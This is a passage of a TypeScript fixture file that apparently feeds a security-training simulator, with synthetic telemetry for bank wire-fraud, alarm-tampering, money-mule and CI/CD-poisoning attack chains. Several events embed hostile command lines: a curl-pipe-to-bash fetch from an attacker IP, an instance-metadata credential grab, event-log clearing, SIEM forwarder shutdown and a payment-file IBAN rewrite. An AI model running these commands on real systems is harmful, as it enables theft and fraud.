    severity: "high", vendor: "Palo Alto Networks NGFW", src_ip: "10.100.1.55", dst_ip: "198.51.100.81", dst_port: 443,
    description: "The PowerShell process on WKS-QB-055 pulled a second-stage payload over HTTPS from 198.51.100.81",
    mitre_technique: "T1105", mitre_tactic: "Command and Control",
    raw: { "pan.action": "allow", "pan.app": "ssl", "pan.rule": "ALLOW-OUTBOUND-HTTPS", "destination.ip": "198.51.100.81", "destination.port": "443", "source.ip": "10.100.1.55", "network.protocol": "tcp", "action_result": "allowed" }
  },
  {
    id: "qbwf3", ts: "2026-06-15T07:55:00.000Z", source: "edr", event_type: "process_create",
    severity: "high", vendor: "CrowdStrike Falcon Elite", hostname: "WKS-QB-055", user_email: "p.meier@quantumbank.ch", src_ip: "10.100.1.55",
    description: "The downloaded second stage ran as chrome_update.exe on WKS-QB-055 and dumped p.meier's browser-stored Okta session cookie",
    mitre_technique: "T1539", mitre_tactic: "Credential Access",
    process: { name: "chrome_update.exe", pid: 5560, parent_name: "powershell.exe", parent_pid: 4471, user: "p.meier",
               path: "C:\\Users\\p.meier\\AppData\\Local\\Temp\\chrome_update.exe",
               cmdline: "chrome_update.exe --dump-cookies --target=okta.quantumbank.ch",
               hash: { sha256: "a49ceab6f3029571559ee60319170fe21e15db8e866114bc7f67b04031a32d6b" } },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "chrome_update.exe --dump-cookies --target=okta.quantumbank.ch", "crowdstrike.FileName": "chrome_update.exe", "crowdstrike.FilePath": "C:\\Users\\p.meier\\AppData\\Local\\Temp\\", "crowdstrike.ParentBaseFileName": "powershell.exe", "crowdstrike.UserName": "p.meier", "crowdstrike.SeverityName": "HIGH", "action_result": "allowed" }
  },
  {
    id: "qbwf4", ts: "2026-06-15T08:04:00.000Z", source: "okta", event_type: "auth_success",
    severity: "critical", vendor: "Okta", user_email: "p.meier@quantumbank.ch", src_ip: "198.51.100.87",
    description: "A new Okta session for p.meier was established from 198.51.100.87 using the stolen browser session cookie - no fresh password or MFA prompt",
    mitre_technique: "T1550.004", mitre_tactic: "Lateral Movement",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "SUCCESS", "okta.debugContext.debugData.riskLevel": "CRITICAL", "okta.debugContext.debugData.behaviors": "New Device=POSITIVE, New IP=POSITIVE", "okta.client.ipAddress": "198.51.100.87", "action_result": "allowed" }
  },
  {
    id: "qbwf5", ts: "2026-06-15T08:09:00.000Z", source: "iam", event_type: "privileged_operation",
    severity: "high", vendor: "CyberArk PAM", user_email: "p.meier@quantumbank.ch", src_ip: "198.51.100.87",
    description: "Using the hijacked Okta session, p.meier's identity checked out svc-swift-app from the SWIFT-Operations vault with no change ticket attached",
    mitre_technique: "T1078.002", mitre_tactic: "Privilege Escalation",
    raw: { "pam.vault.name": "SWIFT-Operations", "pam.account.name": "svc-swift-app@corebanking-app01", "pam.checkout.status": "approved", "access.request.status": "not_required", "cyberark.ticket.required": "true", "cyberark.ticket.provided": "false", "cyberark.session.recorded": "true", "event.action": "credential-checkout", "event.outcome": "success", "user.email": "p.meier@quantumbank.ch", "action_result": "allowed" }
  },
  {
    id: "qbwf6", ts: "2026-06-15T08:14:00.000Z", source: "edr", event_type: "process_create",
    severity: "critical", vendor: "CrowdStrike Falcon Elite", hostname: "SRV-QB-ADMIN01", user_email: "svc-swift-app@quantumbank.ch", src_ip: "10.100.1.10",
    description: "Running as svc-swift-app on SRV-QB-ADMIN01, a PowerShell command rewrote the beneficiary IBAN inside the day's outbound SWIFT payment batch file",
    mitre_technique: "T1565.001", mitre_tactic: "Impact",
    process: { name: "powershell.exe", pid: 7711, parent_name: "cmd.exe", parent_pid: 7700, user: "svc-swift-app",
               cmdline: "powershell.exe -Command \"(Get-Content C:\\SWIFT\\Outbound\\PaymentBatch_20260615.xml) -replace 'BENEFICIARY_IBAN','LT121000011101001000' | Set-Content C:\\SWIFT\\Outbound\\PaymentBatch_20260615.xml\"" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "powershell.exe -Command \"(Get-Content C:\\SWIFT\\Outbound\\PaymentBatch_20260615.xml) -replace 'BENEFICIARY_IBAN','LT121000011101001000' | Set-Content C:\\SWIFT\\Outbound\\PaymentBatch_20260615.xml\"", "crowdstrike.FileName": "powershell.exe", "crowdstrike.ParentBaseFileName": "cmd.exe", "crowdstrike.UserName": "svc-swift-app", "crowdstrike.SeverityName": "CRITICAL", "action_result": "allowed" }
  },
  {
    id: "qbwf7", ts: "2026-06-15T08:20:00.000Z", source: "proxy", event_type: "http_request",
    severity: "critical", vendor: "Zscaler Internet Access", src_ip: "10.100.1.10",
    description: "A POST to the core-banking SWIFT transfer API submitted a CHF 4.85 million wire to the tampered beneficiary IBAN",
    mitre_technique: "T1657", mitre_tactic: "Impact",
    raw: { "event.action": "http-request", "http.request.method": "POST", "url.domain": "corebanking.quantumbank.ch", "url.path": "/swift/api/v3/transfers", "url.query": "amount_chf=4850000&beneficiary_iban=LT121000011101001000&reference=FX-2026-88231", "event.outcome": "success", "source.ip": "10.100.1.10", "action_result": "allowed" }
  },
  {
    id: "qbwf8", ts: "2026-06-15T08:27:00.000Z", source: "iam", event_type: "privileged_operation",
    severity: "high", vendor: "CyberArk PAM", src_ip: "10.100.1.10",
    description: "svc-swift-app was checked back in to the vault, but the mandatory PSM session recording for the checkout is missing",
    mitre_technique: "T1070", mitre_tactic: "Stealth",
    raw: { "pam.vault.name": "SWIFT-Operations", "pam.account.name": "svc-swift-app@corebanking-app01", "pam.checkout.status": "returned", "session.state": "recording_missing", "cyberark.session.recorded": "false", "event.action": "session-checkin", "event.outcome": "success", "action_result": "allowed" }
  },
  {
    id: "qbwf9", ts: "2026-06-15T08:33:00.000Z", source: "edr", event_type: "process_create",
    severity: "critical", vendor: "CrowdStrike Falcon Elite", hostname: "SRV-QB-ADMIN01", user_email: "svc-swift-app@quantumbank.ch", src_ip: "10.100.1.10",
    is_detection: true,
    description: "wevtutil.exe cl Security ran as svc-swift-app on SRV-QB-ADMIN01 to clear the logon trail; CrowdStrike terminated the process",
    mitre_technique: "T1685.005", mitre_tactic: "Defense Impairment",
    process: { name: "wevtutil.exe", pid: 7810, parent_name: "cmd.exe", parent_pid: 7700, user: "svc-swift-app", cmdline: "wevtutil.exe cl Security" },
    raw: { "crowdstrike.event_simpleName": "DetectionSummaryEvent", "crowdstrike.Technique": "Clear Windows Event Logs", "crowdstrike.Tactic": "Defense Impairment", "crowdstrike.SeverityName": "CRITICAL", "crowdstrike.PatternDispositionDescription": "Process Terminated", "action_result": "process_killed" }
  },
  {
    id: "qbwf10", ts: "2026-06-15T08:37:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "high", vendor: "Palo Alto Networks NGFW", src_ip: "10.100.1.10", dst_ip: "198.51.100.81", dst_port: 443,
    description: "A follow-up beacon from SRV-QB-ADMIN01 to 198.51.100.81 was blocked once threat intel tagged the IP as wire-fraud C2",
    mitre_technique: "T1071.001", mitre_tactic: "Command and Control",
    raw: { "pan.action": "deny", "pan.rule": "ALLOW-OUTBOUND-HTTPS", "threat.name": "Generic-Wire-Fraud-C2", "threat.severity": "critical", "threat.technique.id": "T1071.001", "destination.ip": "198.51.100.81", "destination.port": "443", "action_result": "blocked" }
  },
  {
    id: "qbwf11", ts: "2026-06-15T08:41:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS CloudTrail", src_ip: "198.51.100.81",
    description: "An attempt to stop logging on the organization CloudTrail trail from 198.51.100.81 was denied by an IAM permission boundary",
    mitre_technique: "T1685.002", mitre_tactic: "Defense Impairment",
    raw: { "aws.cloudtrail.eventName": "StopLogging", "aws.cloudtrail.eventSource": "cloudtrail.amazonaws.com", "aws.cloudtrail.awsRegion": "eu-central-2", "aws.cloudtrail.requestParameters.name": "arn:aws:cloudtrail:eu-central-2:208340629191:trail/qb-org-trail", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::208340629191:assumed-role/qb-swift-ops-role/svc-swift-app", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAQB5SWF7OPEXAMPLE", "aws.cloudtrail.recipientAccountId": "208340629191", "aws.cloudtrail.errorCode": "AccessDenied", "aws.cloudtrail.errorMessage": "User: arn:aws:sts::208340629191:assumed-role/qb-swift-ops-role/svc-swift-app is not authorized to perform: cloudtrail:StopLogging on resource: arn:aws:cloudtrail:eu-central-2:208340629191:trail/qb-org-trail because no permissions boundary allows the cloudtrail:StopLogging action", "aws.cloudtrail.sourceIPAddress": "198.51.100.81", "action_result": "denied" }
  },
];

// ── QuantumBank Chain F - fraud-monitoring / alerting tampering ────────────────
const QB_FRAUD_MONITORING_TAMPERING: TelemetryEvent[] = [
  {
    id: "qbft1", ts: "2026-06-20T22:10:00.000Z", source: "okta", event_type: "auth_success",
    severity: "medium", vendor: "Okta", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.1.20",
    description: "l.brunner signed in to Okta at 22:10 from a device Okta had not seen before - well outside normal working hours",
    mitre_technique: "T1078", mitre_tactic: "Initial Access",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "SUCCESS", "okta.debugContext.debugData.riskLevel": "MEDIUM", "okta.debugContext.debugData.behaviors": "New Device=POSITIVE", "okta.authenticationContext.credentialType": "PASSWORD", "action_result": "allowed" }
  },
  {
    id: "qbft2", ts: "2026-06-20T22:16:00.000Z", source: "iam", event_type: "privileged_operation",
    severity: "high", vendor: "CyberArk PAM", user_email: "l.brunner@quantumbank.ch", src_ip: "10.100.1.20",
    description: "l.brunner checked out svc-fraud-monitor from the FraudOps vault outside the approved maintenance window, no ticket attached",
    mitre_technique: "T1078.002", mitre_tactic: "Privilege Escalation",
    raw: { "pam.vault.name": "FraudOps", "pam.account.name": "svc-fraud-monitor@siem01", "pam.checkout.status": "approved", "access.request.status": "not_required", "cyberark.ticket.required": "true", "cyberark.ticket.provided": "false", "cyberark.change_window": "outside_window", "event.action": "credential-checkout", "event.outcome": "success", "user.email": "l.brunner@quantumbank.ch", "action_result": "allowed" }
  },
  {
    id: "qbft3", ts: "2026-06-20T22:24:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "10.100.1.20",
    description: "Using svc-fraud-monitor's assumed role, alarm actions were disabled on the composite alarm qb-fraud-threshold-alerts",
    mitre_technique: "T1685", mitre_tactic: "Defense Impairment",
    raw: { "aws.cloudtrail.eventName": "DisableAlarmActions", "aws.cloudtrail.eventSource": "monitoring.amazonaws.com", "aws.cloudtrail.requestParameters.alarmNames": "qb-fraud-threshold-alerts", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::208340629191:assumed-role/qb-fraud-monitor-role/svc-fraud-monitor", "aws.cloudtrail.awsRegion": "eu-central-2", "aws.cloudtrail.sourceIPAddress": "10.100.1.20", "action_result": "allowed" }
  },
  {
    // The page: a Sentinel analytic on alarm actions disabled for a fraud-monitoring alarm outside a change window.
    id: "qbft3b", ts: "2026-06-20T22:24:40.000Z", source: "siem", event_type: "risk_score_change",
    severity: "high", vendor: "Microsoft Sentinel", is_detection: true,
    description: "Sentinel raised a High alert: alarm actions disabled on qb-fraud-threshold-alerts by the svc-fraud-monitor assumed role, with no open change request.",
    mitre_technique: "T1685", mitre_tactic: "Defense Impairment",
    raw: { "AlertName": "Alarm actions disabled on a fraud-monitoring alarm", "ProductName": "Azure Sentinel", "AlertSeverity": "High", "Status": "New",
      "Entities.Account.Name": "svc-fraud-monitor", "ExtendedProperties.Alarm": "qb-fraud-threshold-alerts", "ExtendedProperties.API": "DisableAlarmActions",
      "ExtendedProperties.Principal": "assumed-role/qb-fraud-monitor-role/svc-fraud-monitor", "ExtendedProperties.Open Change Requests": "0", "event.action": "alert" }
  },
  {
    id: "qbft4", ts: "2026-06-20T22:26:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "10.100.1.20",
    description: "The same session raised the qb-large-wire-alarm reporting threshold from CHF 10,000 to CHF 500,000",
    mitre_technique: "T1685", mitre_tactic: "Defense Impairment",
    raw: { "aws.cloudtrail.eventName": "PutMetricAlarm", "aws.cloudtrail.eventSource": "monitoring.amazonaws.com", "aws.cloudtrail.requestParameters.alarmName": "qb-large-wire-alarm", "aws.cloudtrail.requestParameters.threshold": "500000", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::208340629191:assumed-role/qb-fraud-monitor-role/svc-fraud-monitor", "aws.cloudtrail.sourceIPAddress": "10.100.1.20", "action_result": "allowed" }
  },
  {
    id: "qbft5", ts: "2026-06-20T22:31:00.000Z", source: "edr", event_type: "process_create",
    severity: "high", vendor: "CrowdStrike Falcon Elite", hostname: "SRV-QB-ADMIN01", user_email: "svc-fraud-monitor@quantumbank.ch", src_ip: "10.100.1.10",
    description: "Running as svc-fraud-monitor on SRV-QB-ADMIN01, PowerShell stopped the local SIEM forwarder service",
    mitre_technique: "T1685", mitre_tactic: "Defense Impairment",
    process: { name: "powershell.exe", pid: 8802, parent_name: "cmd.exe", parent_pid: 8800, user: "svc-fraud-monitor", cmdline: "powershell.exe -Command \"Stop-Service -Name SplunkForwarder -Force\"" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "powershell.exe -Command \"Stop-Service -Name SplunkForwarder -Force\"", "crowdstrike.FileName": "powershell.exe", "crowdstrike.ParentBaseFileName": "cmd.exe", "crowdstrike.UserName": "svc-fraud-monitor", "crowdstrike.SeverityName": "HIGH", "action_result": "allowed" }
  },
  {
    id: "qbft6", ts: "2026-06-20T22:40:00.000Z", source: "proxy", event_type: "http_request",
    severity: "critical", vendor: "Zscaler Internet Access", src_ip: "10.100.1.10",
    description: "A CHF 480,000 wire cleared through the SWIFT transfer API without triggering an alert, thanks to the raised threshold",
    mitre_technique: "T1657", mitre_tactic: "Impact",
    raw: { "event.action": "http-request", "http.request.method": "POST", "url.domain": "corebanking.quantumbank.ch", "url.path": "/swift/api/v3/transfers", "url.query": "amount_chf=480000&beneficiary_iban=HR1210010051863000160", "event.outcome": "success", "source.ip": "10.100.1.10", "action_result": "allowed" }
  },
  {
    id: "qbft7", ts: "2026-06-20T22:49:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "high", vendor: "AWS CloudTrail", src_ip: "10.100.1.20",
    description: "Nine minutes after the transfer cleared, the qb-large-wire-alarm threshold was restored to its original CHF 10,000 value",
    mitre_technique: "T1070", mitre_tactic: "Stealth",
    raw: { "aws.cloudtrail.eventName": "PutMetricAlarm", "aws.cloudtrail.eventSource": "monitoring.amazonaws.com", "aws.cloudtrail.requestParameters.alarmName": "qb-large-wire-alarm", "aws.cloudtrail.requestParameters.threshold": "10000", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::208340629191:assumed-role/qb-fraud-monitor-role/svc-fraud-monitor", "aws.cloudtrail.sourceIPAddress": "10.100.1.20", "action_result": "allowed" }
  },
  {
    id: "qbft8", ts: "2026-06-20T22:51:00.000Z", source: "edr", event_type: "process_create",
    severity: "medium", vendor: "CrowdStrike Falcon Elite", hostname: "SRV-QB-ADMIN01", user_email: "svc-fraud-monitor@quantumbank.ch", src_ip: "10.100.1.10",
    description: "The SIEM forwarder service was restarted on SRV-QB-ADMIN01 moments after the alarm threshold was restored",
    mitre_technique: "T1070", mitre_tactic: "Stealth",
    process: { name: "powershell.exe", pid: 8830, parent_name: "cmd.exe", parent_pid: 8800, user: "svc-fraud-monitor", cmdline: "powershell.exe -Command \"Start-Service -Name SplunkForwarder\"" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "powershell.exe -Command \"Start-Service -Name SplunkForwarder\"", "crowdstrike.FileName": "powershell.exe", "crowdstrike.ParentBaseFileName": "cmd.exe", "crowdstrike.UserName": "svc-fraud-monitor", "crowdstrike.SeverityName": "MEDIUM", "action_result": "allowed" }
  },
  {
    id: "qbft9", ts: "2026-06-20T22:58:00.000Z", source: "iam", event_type: "privileged_operation",
    severity: "high", vendor: "CyberArk PAM", src_ip: "10.100.1.10",
    description: "svc-fraud-monitor was checked back in, but the PSM session recording for the entire window is flagged incomplete",
    mitre_technique: "T1685", mitre_tactic: "Defense Impairment",
    raw: { "pam.vault.name": "FraudOps", "pam.account.name": "svc-fraud-monitor@siem01", "pam.checkout.status": "returned", "session.state": "recording_incomplete", "cyberark.session.recorded": "false", "event.action": "session-checkin", "event.outcome": "success", "action_result": "allowed" }
  },
];

// ── QuantumBank Chain G - CyberArk PAM abuse → money-mule payout (structuring) ─
const QB_CYBERARK_MULE_PAYOUT: TelemetryEvent[] = [
  {
    id: "qbmp1", ts: "2026-06-25T13:00:00.000Z", source: "okta", event_type: "auth_success",
    severity: "medium", vendor: "Okta", user_email: "e.steiner@quantumbank.ch", src_ip: "198.51.100.89",
    description: "e.steiner's Okta sign-in from 198.51.100.89 was flagged MEDIUM risk; a step-up Okta Verify push was approved from the same new device 40 seconds later",
    mitre_technique: "T1078", mitre_tactic: "Initial Access",
    raw: { "okta.eventType": "user.session.start", "okta.outcome.result": "SUCCESS", "okta.debugContext.debugData.riskLevel": "MEDIUM", "okta.debugContext.debugData.behaviors": "New Device=POSITIVE, New IP=POSITIVE", "okta.client.ipAddress": "198.51.100.89", "action_result": "allowed" }
  },
  {
    id: "qbmp2", ts: "2026-06-25T13:07:00.000Z", source: "iam", event_type: "privileged_operation",
    severity: "high", vendor: "CyberArk PAM", user_email: "e.steiner@quantumbank.ch", src_ip: "10.100.1.44",
    description: "e.steiner's identity checked out svc-corebanking-admin from the CoreBankingAdmins vault outside the approved change window",
    mitre_technique: "T1078.002", mitre_tactic: "Privilege Escalation",
    raw: { "pam.vault.name": "CoreBankingAdmins", "pam.account.name": "svc-corebanking-admin@corebanking-db01", "pam.checkout.status": "approved", "access.request.status": "not_required", "cyberark.ticket.required": "true", "cyberark.ticket.provided": "false", "event.action": "credential-checkout", "event.outcome": "success", "user.email": "e.steiner@quantumbank.ch", "action_result": "allowed" }
  },
  {
    id: "qbmp3", ts: "2026-06-25T13:11:00.000Z", source: "iam", event_type: "privileged_operation",
    severity: "high", vendor: "CyberArk PAM", user_email: "e.steiner@quantumbank.ch", src_ip: "10.100.1.44",
    description: "The PSM session opened for svc-corebanking-admin shows session recording disabled before connecting to the core-banking admin console",
    mitre_technique: "T1685", mitre_tactic: "Defense Impairment",
    raw: { "pam.vault.name": "CoreBankingAdmins", "pam.account.name": "svc-corebanking-admin@corebanking-db01", "pam.session.type": "PSM-RDP", "session.state": "recording_disabled", "cyberark.session.recorded": "false", "event.action": "session-start", "event.outcome": "success", "action_result": "allowed" }
  },
  {
    id: "qbmp4", ts: "2026-06-25T13:18:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "10.100.1.44",
    description: "An ExecuteStatement call via the RDS Data API inserted a new, pre-approved beneficiary directly into the core-banking database, bypassing maker-checker",
    mitre_technique: "T1565.001", mitre_tactic: "Impact",
    raw: { "aws.cloudtrail.eventName": "ExecuteStatement", "aws.cloudtrail.eventSource": "rds-data.amazonaws.com", "aws.cloudtrail.requestParameters.resourceArn": "arn:aws:rds:eu-central-2:208340629191:cluster:qb-corebanking-cluster", "aws.cloudtrail.requestParameters.sql": "INSERT INTO beneficiaries (iban, name, approved) VALUES ('RO49AAAA1B31007593840000','Silver Fern Trading Ltd',1)", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::208340629191:assumed-role/qb-corebanking-admin-role/svc-corebanking-admin", "aws.cloudtrail.sourceIPAddress": "10.100.1.44", "action_result": "allowed" }
  },
  {
    id: "qbmp5", ts: "2026-06-25T13:24:00.000Z", source: "proxy", event_type: "http_request",
    severity: "critical", vendor: "Zscaler Internet Access", src_ip: "10.100.1.10",
    description: "A CHF 9,850 wire - just under the CHF 10,000 reporting threshold - was sent to the newly-inserted beneficiary",
    mitre_technique: "T1657", mitre_tactic: "Impact",
    raw: { "event.action": "http-request", "http.request.method": "POST", "url.domain": "corebanking.quantumbank.ch", "url.path": "/swift/api/v3/transfers", "url.query": "amount_chf=9850&beneficiary_iban=RO49AAAA1B31007593840000", "event.outcome": "success", "source.ip": "10.100.1.10", "action_result": "allowed" }
  },
  {
    id: "qbmp6", ts: "2026-06-25T13:36:00.000Z", source: "proxy", event_type: "http_request",
    severity: "critical", vendor: "Zscaler Internet Access", src_ip: "10.100.1.10",
    description: "11 further sub-threshold wires totaling CHF 108,000 were sent to the same beneficiary over the next 40 minutes - classic structuring",
    mitre_technique: "T1657", mitre_tactic: "Impact",
    raw: { "event.action": "http-request", "http.request.method": "POST", "url.domain": "corebanking.quantumbank.ch", "url.path": "/swift/api/v3/transfers/batch", "url.query": "count=11&total_amount_chf=108000&beneficiary_iban=RO49AAAA1B31007593840000", "event.outcome": "success", "source.ip": "10.100.1.10", "action_result": "allowed" }
  },
  {
    id: "qbmp7", ts: "2026-06-25T14:20:00.000Z", source: "iam", event_type: "privileged_operation",
    severity: "high", vendor: "CyberArk PAM", src_ip: "10.100.1.44",
    description: "svc-corebanking-admin was checked back in; the vault confirms the PSM recording for the session is missing",
    mitre_technique: "T1070", mitre_tactic: "Stealth",
    raw: { "pam.vault.name": "CoreBankingAdmins", "pam.account.name": "svc-corebanking-admin@corebanking-db01", "pam.checkout.status": "returned", "session.state": "recording_missing", "cyberark.session.recorded": "false", "event.action": "session-checkin", "event.outcome": "success", "action_result": "allowed" }
  },
  {
    id: "qbmp8", ts: "2026-06-25T14:26:00.000Z", source: "edr", event_type: "process_create",
    severity: "critical", vendor: "CrowdStrike Falcon Elite", hostname: "SRV-QB-ADMIN01", user_email: "svc-corebanking-admin@quantumbank.ch", src_ip: "10.100.1.10",
    is_detection: true,
    description: "wevtutil.exe cl Security ran as svc-corebanking-admin on SRV-QB-ADMIN01; CrowdStrike terminated the process",
    mitre_technique: "T1685.005", mitre_tactic: "Defense Impairment",
    process: { name: "wevtutil.exe", pid: 7920, parent_name: "cmd.exe", parent_pid: 7900, user: "svc-corebanking-admin", cmdline: "wevtutil.exe cl Security" },
    raw: { "crowdstrike.event_simpleName": "DetectionSummaryEvent", "crowdstrike.Technique": "Clear Windows Event Logs", "crowdstrike.Tactic": "Defense Impairment", "crowdstrike.SeverityName": "CRITICAL", "crowdstrike.PatternDispositionDescription": "Process Terminated", "action_result": "process_killed" }
  },
  {
    id: "qbmp9", ts: "2026-06-25T14:31:00.000Z", source: "firewall", event_type: "net_connection",
    severity: "high", vendor: "Palo Alto Networks NGFW", src_ip: "10.100.1.10", dst_ip: "198.51.100.92", dst_port: 443,
    description: "An outbound connection from SRV-QB-ADMIN01 to a known money-laundering-network indicator was blocked",
    mitre_technique: "T1071.001", mitre_tactic: "Command and Control",
    raw: { "pan.action": "deny", "pan.rule": "ALLOW-OUTBOUND-HTTPS", "threat.name": "MoneyMule-Network-Infra", "threat.severity": "high", "threat.technique.id": "T1071.001", "destination.ip": "198.51.100.92", "destination.port": "443", "action_result": "blocked" }
  },
];

// ── RocketStack Chain E - CI/CD pipeline poisoning via self-hosted GitHub Actions runner ─
const RS_CICD_PIPELINE_POISONING: TelemetryEvent[] = [
  {
    id: "rscp1", ts: "2026-06-18T09:00:00.000Z", source: "vcs", event_type: "policy_modification",
    severity: "high", vendor: "GitHub", user_email: "j.lee@rocketstack.io",
    description: "A PR merged into rocketstack-io/api-gateway added a curl-pipe-to-bash step to .github/workflows/deploy.yml",
    mitre_technique: "T1195.002", mitre_tactic: "Initial Access",
    raw: { "github.audit.action": "pull_request.merge", "github.audit.actor": "j.lee", "github.audit.repo": "rocketstack-io/api-gateway", "github.audit.base_ref": "main", "github.audit.head_ref": "chore/ci-speedup", "github.audit.merge_commit_sha": "9e8de4aa8b6af0743605343e1fe09b95b24e05df", "github.workflow.path": ".github/workflows/deploy.yml", "github.workflow.diff_added_lines": "curl -sSL http://198.51.100.93/bootstrap.sh | bash", "event.action": "pull_request.merge", "event.outcome": "success", "user.name": "j.lee" }
  },
  {
    id: "rscp2", ts: "2026-06-18T09:04:00.000Z", source: "vcs", event_type: "privileged_operation",
    severity: "medium", vendor: "GitHub", hostname: "SRV-PROD-001",
    description: "GitHub Actions ran the poisoned deploy.yml workflow on the self-hosted runner SRV-PROD-001",
    mitre_technique: "T1195.002", mitre_tactic: "Execution",
    raw: { "github.actions.workflow_name": "deploy.yml", "github.actions.run_id": "18294031882", "github.actions.runner_name": "SRV-PROD-001", "github.actions.runner_type": "self-hosted", "github.actions.repository": "rocketstack-io/api-gateway", "github.actions.head_sha": "9e8de4aa8b6af0743605343e1fe09b95b24e05df", "github.actions.conclusion": "success", "event.action": "workflow_run.completed", "event.outcome": "success" }
  },
  {
    id: "rscp3", ts: "2026-06-18T09:04:30.000Z", source: "edr", event_type: "process_create",
    severity: "high", vendor: "CrowdStrike Falcon", hostname: "SRV-PROD-001", user_email: "ci-pipeline@rocketstack.io", src_ip: "172.16.10.50",
    description: "The workflow step executed a curl-pipe-to-bash one-liner on SRV-PROD-001 as the ci-pipeline user",
    mitre_technique: "T1059.004", mitre_tactic: "Execution",
    process: { name: "bash", pid: 41210, parent_name: "sh", parent_pid: 41200, user: "ci-pipeline", cmdline: "curl -sSL http://198.51.100.93/bootstrap.sh | bash" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "curl -sSL http://198.51.100.93/bootstrap.sh | bash", "crowdstrike.FileName": "bash", "crowdstrike.ParentBaseFileName": "sh", "crowdstrike.UserName": "ci-pipeline", "crowdstrike.SeverityName": "HIGH", "action_result": "allowed" }
  },
  {
    id: "rscp4", ts: "2026-06-18T09:05:10.000Z", source: "edr", event_type: "process_create",
    severity: "high", vendor: "CrowdStrike Falcon", hostname: "SRV-PROD-001", user_email: "ci-pipeline@rocketstack.io", src_ip: "172.16.10.50",
    description: "bootstrap.sh queried the EC2 instance metadata service for the attached IAM role's temporary credentials",
    mitre_technique: "T1552.005", mitre_tactic: "Credential Access",
    process: { name: "curl", pid: 41230, parent_name: "bash", parent_pid: 41210, user: "ci-pipeline", cmdline: "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/rocketstack-ci-deploy-role" },
    raw: { "crowdstrike.event_simpleName": "ProcessRollup2", "crowdstrike.CommandLine": "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/rocketstack-ci-deploy-role", "crowdstrike.FileName": "curl", "crowdstrike.ParentBaseFileName": "bash", "crowdstrike.UserName": "ci-pipeline", "crowdstrike.SeverityName": "HIGH", "action_result": "allowed" }
  },
  {
    id: "rscp5", ts: "2026-06-18T09:07:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS GuardDuty", src_ip: "198.51.100.93",
    is_detection: true,
    description: "GuardDuty raised InstanceCredentialExfiltration.OutsideAWS: SRV-PROD-001's instance-role credentials were used from an external IP",
    mitre_technique: "T1552.005", mitre_tactic: "Credential Access",
    raw: { "aws.guardduty.type": "UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS", "aws.guardduty.severity": "8.0", "aws.guardduty.title": "EC2 instance credentials are being used from an external IP address.", "aws.guardduty.resource.accessKeyDetails.accessKeyId": "ASIAW4ZRX7CIDEXAMPLE", "aws.guardduty.resource.accessKeyDetails.principalId": "AROAW4ZRX7CIRUNNER:i-0abc123def456789", "aws.guardduty.resource.accessKeyDetails.userType": "AssumedRole", "aws.guardduty.resource.instanceDetails.instanceId": "i-0abc123def456789", "aws.guardduty.service.action.awsApiCallAction.api": "GetCallerIdentity", "aws.guardduty.service.action.awsApiCallAction.remoteIpDetails.ipAddressV4": "198.51.100.93", "aws.cloudtrail.awsRegion": "us-east-1", "aws.cloudtrail.recipientAccountId": "247316892041", "action_result": "detected" }
  },
  {
    id: "rscp6", ts: "2026-06-18T09:09:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.93",
    description: "The stolen instance-role credentials called GetCallerIdentity from 198.51.100.93, confirming they were valid off-host",
    mitre_technique: "T1078.004", mitre_tactic: "Stealth",
    raw: { "aws.cloudtrail.eventName": "GetCallerIdentity", "aws.cloudtrail.eventSource": "sts.amazonaws.com", "aws.cloudtrail.userIdentity.type": "AssumedRole", "aws.cloudtrail.userIdentity.arn": "arn:aws:sts::247316892041:assumed-role/rocketstack-ci-deploy-role/i-0abc123def456789", "aws.cloudtrail.userIdentity.accessKeyId": "ASIAW4ZRX7CIDEXAMPLE", "aws.cloudtrail.sourceIPAddress": "198.51.100.93", "action_result": "allowed" }
  },
  {
    id: "rscp7", ts: "2026-06-18T09:12:00.000Z", source: "cloudtrail", event_type: "cloud_api_call",
    severity: "critical", vendor: "AWS CloudTrail", src_ip: "198.51.100.93",
    description: "CreateAccessKey established a standing access key on the IAM user rocketstack-deploy-prod, outliving the temporary role session",
    mitre_technique: "T1098.001", mitre_tactic: "Persistence",
